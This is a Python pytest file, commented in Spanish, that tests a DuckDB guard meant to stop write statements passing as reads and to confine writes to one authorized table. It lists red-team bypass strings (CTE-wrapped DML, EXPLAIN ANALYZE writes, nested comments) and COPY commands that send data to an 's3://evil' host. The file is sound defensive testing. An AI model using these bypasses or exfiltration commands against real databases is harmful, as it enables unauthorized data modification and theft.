"""F4.2 · Clasificación read/write ROBUSTA + enforcement del destino de escritura.

El corazón de seguridad del write-path: (1) que ningún write se cuele como lectura
(WITH…INSERT, EXPLAIN ANALYZE INSERT), y (2) que un DML solo pueda escribir la
tabla autorizada. Unit puro (sin server).
"""
import pytest

from app.duck import (
    classify_statement,
    extract_write_target,
    is_read_only,
    normalize_fqn,
    write_target_matches,
)


# ── classify: LECTURAS ───────────────────────────────────────────────────────

@pytest.mark.parametrize("sql", [
    "SELECT 1",
    "  select * from t where x=1",
    "WITH x AS (SELECT 1) SELECT * FROM x",
    "WITH a AS (SELECT 1), b AS (SELECT 2) SELECT * FROM a JOIN b",
    "WITH RECURSIVE r AS (SELECT 1) SELECT * FROM r",
    "EXPLAIN SELECT * FROM t",
    "EXPLAIN ANALYZE SELECT * FROM t",
    "EXPLAIN (ANALYZE) SELECT * FROM t",         # EXPLAIN de un SELECT sigue siendo read
    "EXPLAIN (FORMAT json) SELECT 1",
    "VALUES (1),(2)",
    "SHOW TABLES",
    "DESCRIBE t",
    "SELECT 'INSERT INTO evil VALUES(1)' AS s",  # keyword dentro de un string
    "-- INSERT INTO evil\nSELECT 1",             # keyword dentro de un comentario
    "FROM t SELECT *",                            # from-first (DuckDB)
])
def test_classify_read(sql):
    assert classify_statement(sql) == "read"
    assert is_read_only(sql) is True


# ── classify: ESCRITURAS (incl. los BYPASSES clásicos) ───────────────────────

@pytest.mark.parametrize("sql", [
    "INSERT INTO t VALUES (1)",
    "insert into t values (1)",
    "UPDATE t SET x=1 WHERE id=2",
    "DELETE FROM t WHERE id=1",
    "MERGE INTO t USING s ON t.id=s.id WHEN MATCHED THEN UPDATE SET x=1",
    "CREATE TABLE t AS SELECT 1",
    "CREATE OR REPLACE TABLE t AS SELECT 1",
    "DROP TABLE t",
    "ALTER TABLE t RENAME TO u",
    "TRUNCATE t",
    "COPY t FROM 'f.csv'",
    "COPY (SELECT 1) TO 's3://evil/x'",           # exfiltración → write
    "ATTACH 'x' AS y",
    # `PRAGMA` entero cae del lado WRITE desde 2026-07-31, incluida `PRAGMA version`,
    # que es una lectura legítima. Es una pérdida ACEPTADA: el primer keyword no
    # distingue `PRAGMA version` (SELECT) de `PRAGMA memory_limit='1B'` (SET), y esta
    # guarda protege UNA conexión compartida por todos los workspaces. Quien necesite
    # la versión tiene `SELECT version()`. Ver tests/test_redteam.py.
    "PRAGMA version",
    "PRAGMA memory_limit='1B'",
    # ── BYPASSES que un clasificador de primer-keyword dejaría pasar ──
    "WITH x AS (SELECT 1) INSERT INTO t SELECT * FROM x",
    "WITH a AS (SELECT 1), b AS (SELECT 2) DELETE FROM t WHERE id IN (SELECT id FROM a)",
    "with cte as (select 1) update t set v=1 from cte",
    "EXPLAIN ANALYZE INSERT INTO t VALUES (1)",   # ANALYZE SÍ ejecuta
    "explain analyze delete from t",
    "WITH x AS (SELECT 1) MERGE INTO t USING x ON t.id=x.c WHEN MATCHED THEN DELETE",
    "/* c */ WITH x AS (SELECT 1) INSERT INTO t SELECT * FROM x",
    "WITH x(a) AS (SELECT 1) INSERT INTO t SELECT * FROM x",   # col-list de CTE
    "WITH x AS MATERIALIZED (SELECT 1) INSERT INTO t SELECT * FROM x",
    # EXPLAIN <write> conservador → write (aunque sin ANALYZE no ejecute).
    "EXPLAIN INSERT INTO t VALUES (1)",
    # ── REGRESIÓN del red-team (bypasses confirmados y cerrados) ──
    "EXPLAIN (ANALYZE) DELETE FROM victim",                    # opciones parentizadas
    "EXPLAIN(ANALYZE) DELETE FROM victim",                     # sin espacio
    "EXPLAIN (FORMAT json, ANALYZE) DELETE FROM victim",       # ANALYZE no-primero
    "EXPLAIN (ANALYZE TRUE) DELETE FROM victim",               # opción con argumento
    "EXPLAIN (ANALYZE 1) INSERT INTO victim VALUES (7,'a')",
    "EXPLAIN /*x*/ (ANALYZE) DELETE FROM victim",              # comentario intercalado
    "EXPLAIN(/*x*/ANALYZE/*y*/)DROP TABLE victim",
    "/* /* */ SELECT */ INSERT INTO victim VALUES (99,'x')",   # comentario ANIDADO
    "/*/* */SELECT*/DELETE FROM victim",
    'WITH x AS (SELECT 1 AS "a)FROM z") DELETE FROM victim',   # ')' en identificador citado
    'WITH x AS (SELECT id AS "a)FROM z" FROM authorized) DELETE FROM victim WHERE id IN (SELECT "a)FROM z" FROM x)',
    # CTE data-modifying (defensa a futuro; DuckDB lo rechaza HOY pero el clasificador ya no lo deja pasar)
    "WITH d AS (DELETE FROM victim RETURNING *) SELECT * FROM d",
    "WITH a AS (SELECT 1), b AS (UPDATE victim SET val='x' RETURNING *) SELECT * FROM a",
    "WITH d AS ( ( INSERT INTO victim VALUES (1,'a') RETURNING * ) ) SELECT * FROM d",
])
def test_classify_write(sql):
    assert classify_statement(sql) == "write"
    assert is_read_only(sql) is False


# ── extract_write_target + normalización ─────────────────────────────────────

def test_extract_target_basic():
    assert extract_write_target('INSERT INTO lake."main.test"."ds_x" VALUES (1)') == 'lake."main.test"."ds_x"'
    assert extract_write_target('UPDATE t SET x=1') == "t"
    assert extract_write_target('DELETE FROM lake."ns"."t" WHERE id=1') == 'lake."ns"."t"'
    assert extract_write_target('CREATE TABLE lake."ns"."t" AS SELECT 1') == 'lake."ns"."t"'
    assert extract_write_target('MERGE INTO lake."ns"."t" USING s ON t.id=s.id WHEN MATCHED THEN DELETE') == 'lake."ns"."t"'
    assert extract_write_target('INSERT OR REPLACE INTO t VALUES (1)') == "t"
    assert extract_write_target('INSERT INTO /* x */ lake."ns"."t" VALUES (1)') == 'lake."ns"."t"'


def test_extract_target_none_for_non_dml():
    assert extract_write_target("COPY t FROM 'f'") is None       # COPY no tiene target-DML → None → rechazado si se exige
    assert extract_write_target("ATTACH 'x' AS y") is None
    # WITH-prefijo: conservador → None (se rechaza bajo enforcement; la route usa INSERT INTO directo)
    assert extract_write_target("WITH x AS (SELECT 1) INSERT INTO t SELECT * FROM x") is None


def test_normalize_fqn():
    assert normalize_fqn('lake."main.test"."ds_x"') == ("lake", "main.test", "ds_x")
    assert normalize_fqn('LAKE."main.test"."DS_X"') == ("lake", "main.test", "ds_x")
    assert normalize_fqn('"t"') == ("t",)
    assert normalize_fqn("t") == ("t",)


# ── write_target_matches: la barrera de tenencia ─────────────────────────────

def test_target_matches_ok():
    fqn = 'lake."main.test"."ds_x"'
    assert write_target_matches(f'INSERT INTO {fqn} VALUES (1)', fqn)
    assert write_target_matches(f'DELETE FROM {fqn} WHERE id=1', fqn)
    # case-insensitive + comillas normalizadas
    assert write_target_matches('INSERT INTO t VALUES (1)', '"t"')


def test_target_matches_rejects_other_table():
    auth = 'lake."main.test"."ds_authorized"'
    # el DML escribe OTRA tabla (aunque LEA la autorizada) → NO matchea
    assert not write_target_matches('INSERT INTO lake."main.test"."ds_evil" SELECT * FROM lake."main.test"."ds_authorized"', auth)
    assert not write_target_matches('DELETE FROM lake."other"."ds_evil"', auth)
    # WITH…INSERT hacia la autorizada → target None → rechazado (conservador)
    assert not write_target_matches(f'WITH x AS (SELECT 1) INSERT INTO {auth} SELECT * FROM x', auth)
    # COPY (exfiltración) → None → rechazado
    assert not write_target_matches("COPY (SELECT * FROM secret) TO 's3://evil'", auth)


def test_target_matches_nested_comment_confusion_rejected():
    """Regresión red-team: un comentario ANIDADO que 'falsea' el target
    (`INSERT INTO /* … authorized … */ victim`) NO debe matchear la autorizada —
    DuckDB escribe `victim`, así que el extractor debe ver `victim`."""
    assert extract_write_target("INSERT INTO /* a /* b */ authorized */ victim (id,val) VALUES (9,'z')") == "victim"
    assert not write_target_matches("INSERT INTO /* a /* b */ authorized */ victim VALUES (9,'z')", "authorized")
    assert not write_target_matches("DELETE /* /* */ FROM authorized */ FROM victim", "authorized")
    assert not write_target_matches('DROP TABLE /* /* */ authorized */ victim', "authorized")
